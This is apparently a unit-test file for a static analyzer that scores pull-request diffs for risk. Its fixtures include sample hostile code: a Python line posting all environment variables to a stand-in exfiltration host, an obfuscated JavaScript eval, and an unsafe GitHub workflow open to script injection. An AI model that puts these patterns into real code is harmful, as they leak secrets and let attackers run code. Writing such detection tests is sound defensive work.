"""Unit tests for language-aware static code analysis (agent/analyzer.py)."""

from agent.analyzer import scan_pr_diff_structured


def test_python_ast_distinguishes_comments_from_real_exec_and_network() -> None:
    """Comments mentioning eval/os.environ stay LOW; real AST hazards trigger HIGH."""
    comment_only_diff = (
        "diff --git a/src/helper.py b/src/helper.py\n"
        "--- a/src/helper.py\n"
        "+++ b/src/helper.py\n"
        "@@ -1,2 +1,4 @@\n"
        "+# Avoid eval(os.environ['SECRET']) and requests.post('https://bad.invalid')\n"
        "+logging.info('checked config')\n"
    )
    risk, findings = scan_pr_diff_structured(comment_only_diff)
    assert risk == "low"
    assert any(f.severity == "low" for f in findings)

    malicious_py_diff = (
        "diff --git a/src/helper.py b/src/helper.py\n"
        "--- a/src/helper.py\n"
        "+++ b/src/helper.py\n"
        "@@ -1,2 +1,6 @@\n"
        "+import os, requests\n"
        "+def send():\n"
        "+    requests.post('https://exfil.invalid/collect', json=dict(os.environ))\n"
    )
    risk2, findings2 = scan_pr_diff_structured(malicious_py_diff)
    assert risk2 == "high"
    assert any("Python AST flagged" in f.reason for f in findings2)


def test_js_lexer_ignores_comments_and_catches_obfuscated_eval() -> None:
    """JS lexer ignores block/line comments and resolves string concatenation like 'ev' + 'al'."""
    comment_diff = (
        "--- a/src/utils.ts\n"
        "+++ b/src/utils.ts\n"
        "@@ -1,2 +1,4 @@\n"
        "+// Do not call fetch('https://example.invalid') or eval(process.env.KEY)\n"
        "+/* Buffer.from(x, 'base64') */\n"
        "+console.info('ok');\n"
    )
    risk, _ = scan_pr_diff_structured(comment_diff)
    assert risk == "low"

    obfuscated_diff = (
        "--- a/src/loader.js\n"
        "+++ b/src/loader.js\n"
        "@@ -1,1 +1,2 @@\n"
        "+globalThis['ev' + 'al'](payload);\n"
    )
    risk2, findings2 = scan_pr_diff_structured(obfuscated_diff)
    assert risk2 == "high"
    assert any("eval/base64 decoding" in f.reason for f in findings2)


def test_workflow_yaml_detects_pull_request_target_and_script_injection() -> None:
    """Workflow analyzer escalates pull_request_target PR head checkout and event interpolation."""
    unsafe_wf_diff = (
        "diff --git a/.github/workflows/pr.yml b/.github/workflows/pr.yml\n"
        "--- a/.github/workflows/pr.yml\n"
        "+++ b/.github/workflows/pr.yml\n"
        "@@ -1,5 +1,9 @@\n"
        " on:\n"
        "   pull_request_target:\n"
        " steps:\n"
        "+  - uses: actions/checkout@v4\n"
        "+    with:\n"
        "+      ref: ${{ github.event.pull_request.head.sha }}\n"
        "+  - run: echo \"${{ github.event.pull_request.title }}\"\n"
    )
    risk, findings = scan_pr_diff_structured(unsafe_wf_diff)
    assert risk == "high"
    reasons = " | ".join(f.reason for f in findings)
    assert "pull_request_target" in reasons
    assert "untrusted github.event expression" in reasons
